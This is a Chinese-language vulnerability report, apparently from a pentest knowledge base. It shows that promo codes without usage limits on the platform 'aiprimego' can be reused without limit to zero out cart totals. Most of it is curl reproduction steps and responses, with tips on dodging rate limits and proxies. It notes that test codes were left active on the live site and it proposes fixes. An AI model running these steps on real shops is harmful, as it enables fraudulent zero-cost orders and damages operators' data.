# aiprimego：促销码 usage_limit 缺失 → 100% order 级折扣码全平台无限复用

## 一、一句话结论

aiprimego（Next.js App Router BFF + Medusa 风格 promotion 引擎）的买家侧促销码应用入口
（Server Action `applyPromoCode`，经 `Next-Action` 头分发）**只校验码是否存在/可用，不校验使用次数**：

- 服务端促销对象为 `limit=null`、`used=0`、`application_method={type:percentage, value:100, target_type:order, allocation:across}`、`rules/target_rules/buy_rules` 全空；
- 该码在同一车重复提交、在**第二辆车**、在**无任何身份的全新匿名会话**上均返回 `{"ok":true}` 并把 `total` 归零；
- 重复提交是**幂等**的（total 恒 0，不产生负值或二次折扣），但服务端**从不返回 already-applied / 次数上限**。

⇒ `limit=null` 在该实现下等价于「不限车、不限人、不限次」。匿名车由服务端随响应签发 `_apg_cart`，
所以放大成本为零：新建一个会话 = 一辆新车 = 一次新的 100% 减免。

## 二、前置条件

1. **无需任何账号/凭据**：`POST /<任意商品页>` 触发 `addToCart` 动作，响应头 `set-cookie: _apg_cart=cart_...`
   即服务端签发的匿名购物车，可无限新建。
2. **一枚 order 级 100% 折扣码**，其服务端对象满足 `limit=null`、`status=active`、`rules` 全空。
   这类码可由**待审核（pending_approval）自助卖家**直接创建，链路见 kb#892
   （`POST /vendor/promotions`，`value=100 / target_type=order`）。
3. 执行机直连目标：`curl -4 -sk --noproxy '*'`；每发间隔 ≥2s（避免边缘层限速）。
4. Next-Action 哈希必须**当轮现取**（随构建轮换），来源是 `/cart` 等页面引用的 `/_next/static/chunks/*.js`
   里的 `createServerReference('<40位hex>')`，分别对应 `addToCart` 与 `applyPromoCode`。

## 三、复现步骤

```bash
T=https://<target>; JAR=jar.txt
A_ADD=<addToCart hash>; A_PROMO=<applyPromoCode hash>

# 1) 匿名建车（零身份），拿到非零基线
curl -sk --noproxy '*' -c $JAR -D hdr.txt -X POST "$T/<任意商品页>" \
  -H "Next-Action: $A_ADD" -H 'Content-Type: text/plain;charset=UTF-8' -H 'Accept: text/x-component' \
  --data-binary '[{"offerId":"<offerId>","quantity":1,"locale":"en"}]'
#  → HTTP/2 200
#    set-cookie: _apg_cart=cart_xxx; Path=/; Max-Age=2592000; Secure; HttpOnly; SameSite=lax
curl -sk --noproxy '*' -b $JAR -c $JAR "$T/api/cart/summary"
#  → {"count":1,"total":65,"currency":"usd"}

# 2) 套码
curl -sk --noproxy '*' -b $JAR -c $JAR -X POST "$T/<任意商品页>" \
  -H "Next-Action: $A_PROMO" -H 'Content-Type: text/plain;charset=UTF-8' -H 'Accept: text/x-component' \
  --data-binary '["<PROMO_CODE>","en"]'
#  → HTTP/2 200  (98 bytes)
#    1:{"ok":true,"data":"$undefined"}
curl -sk --noproxy '*' -b $JAR -c $JAR "$T/api/cart/summary"
#  → {"count":1,"total":0,"currency":"usd"}        ← total 65 → 0

# 3) 跨车（另一辆车，promoCodes 原本为空）
#    车 A 基线 4 件。第一次套码 total 4→0；再发 2 次仍 ok:true，total 恒 0
#    同码投到车 B（基线 count=1/total=65）同样 65→0，且无 _apg_jwt 的全新匿名会话也成立

# 4) 阴性对照（必做）
curl ... --data-binary '["NOPE-12345","en"]'
#  → 1:{"ok":false,"error":"That code is not valid."}     summary 不变
```

实测回放（2026-11-11，同码 `limit=null` 对象）：

| 步骤 | 观测 |
|---|---|
| 车 A 基线 | `{"count":4,"total":4}`，`/cart` flight `promoCodes:[]` |
| 车 A 第 1 发 | `ok:true` → `{"count":4,"total":0}` |
| 车 A 第 2/3 发 | 仍 `ok:true`，`total` 恒 0（无 already-applied，无二次折扣） |
| 匿名车 C 基线（无 `_apg_jwt`） | `{"count":1,"total":65}` |
| 匿名车 C 套同码 | `ok:true` → `{"count":1,"total":0}` |
| 阴性对照 ×3（不存在/同批其它码） | `{"ok":false,"error":"That code is not valid."}`，金额不变 |

## 四、判据

| 观测 | 含义 |
|---|---|
| 促销对象 `limit == null` 且 `used == 0` | 无使用次数上限（根因前提） |
| `rules == [] && target_rules == [] && buy_rules == []` | 无人群/商品/最低金额条件，全平台通用 |
| `application_method.type == "percentage" && value == 100 && target_type == "order"` | 整单 100% 减免 |
| 套码返回 `1:{"ok":true,...}` 且 `/api/cart/summary` 的 `total` 归零 | 真实进入促销引擎并生效 |
| **换一辆车/换一个无身份新会话仍归零** | 无 per-cart / per-user 约束 |
| **同车重复提交仍 ok:true** | 无 per-code 使用计数（注意是幂等，不是金额放大） |
| 同 action 投无效码返回 `ok:false "That code is not valid."` | 排除「action 恒回 ok:true」的假阳性 |

## 五、常见失败原因

- `{"ok":false,"error":"That code is not valid."}`：码已下架/被删/非 active，或不是 order 级 100%（作用域或 value 不符）。
  有卖家侧权限时先 `GET /vendor/promotions` 复核对象原值。
- `404` / `"Failed to find Server Action"`：`Next-Action` 哈希来自旧构建，必须从当前 chunk 重新提取。
- 响应体形态异常 / 403：走了平台代理，改 `--noproxy '*'` 直连（本类目标最常见的假阴性来源）。
- 只测了一次：单次归零只能证明码有效，**必须**做「换车 + 换匿名会话」才证明无限复用。
- 把「重复提交仍 ok:true」写成金额放大：实测是幂等的（total 恒 0、无负值），别夸大。

## 六、影响与边界

- 价格侧得到「任意订单总额 0」，但**0 元购物车 ≠ 拿到卡**：仍需下单/支付校验/发卡链路；本条定位为 medium。
- 与 kb#892（待审核卖家可建全平台 100% 码）组合，构成「零成本造码 → 零成本零元下单」的完整价格链。
- 残留：验证期间留下若干 `status=active` 的促销码（含本条的官方 seller 码），收尾未清理；复测时优先用自建码，
  避免持续影响真实平台数据。

## 七、修复建议

1. 促销码落库时强制 `limit` 非空（或全局默认 1/账号），并在 apply 时原子递增 `used` 并做上限判定。
2. 建立 per-cart（同一车已含该码则拒绝或幂等返回 `already_applied`）+ per-user/per-email + per-code 三重计数。
3. 对 `target_type=order` 且 `value>=阈值` 的码（尤其 `rules` 全空）强制人工审核，并禁止匿名会话套用。
4. 复用前先查 `used`，与前端展示解耦，防并发绕过（先读后写需加锁/唯一约束）。